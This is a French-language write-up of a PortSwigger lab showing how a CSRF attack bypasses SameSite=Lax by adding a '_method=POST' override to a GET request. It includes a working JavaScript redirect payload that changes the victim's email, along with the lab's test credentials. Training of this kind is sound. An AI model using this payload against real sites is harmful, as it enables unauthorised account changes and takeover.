---
icon: repeat
---

# Contournement SameSite=Lax via override de méthode

### SameSite Lax bypass via method override

{% embed url="https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-lax-bypass-via-method-override" %}

La fonctionnalité de changement d’adresse e-mail du laboratoire est vulnérable à une attaque CSRF. Le site utilise SameSite=Lax, mais il est possible de contourner cette protection en forçant la requête en méthode POST via un paramètre d’override (`&_method=POST`) dans l’URL.

**Objectif**\
Héberger une charge (exploit) sur l’exploit server qui effectue une requête de changement d’e-mail au nom de la victime pour résoudre le lab.

**Identifiants (compte test)**\
`wiener : peter`

<figure><img src="../../.gitbook/assets/{2A75D4A2-7EC1-4A62-9294-5A892446CA45}.png" alt=""><figcaption></figcaption></figure>

* Une requête GET vers l’endpoint de changement d’e-mail renvoie que la méthode n’est pas autorisée.
* L’ajout du paramètre `&_method=POST` dans l’URL fait accepter la requête (le site accepte l’override pour traiter la requête comme un POST), ce qui permet d’exécuter l’action malgré SameSite=Lax.

```
&_method=POST
```

<figure><img src="../../.gitbook/assets/{9E85C77F-0B42-4F43-BE0C-FC97D0E7FE73}.png" alt=""><figcaption></figcaption></figure>

#### **Exploit serveur d’exploit**

Le script suivant redirige la victime vers l’URL de changement d’e-mail en incluant le paramètre d’override pour forcer un POST :

```javascript
<script>
  location="https://0af800380365a127808f0396006100a2.web-security-academy.net/my-account/change-email?email=hacked%40test.com&_method=POST";
</script>
```
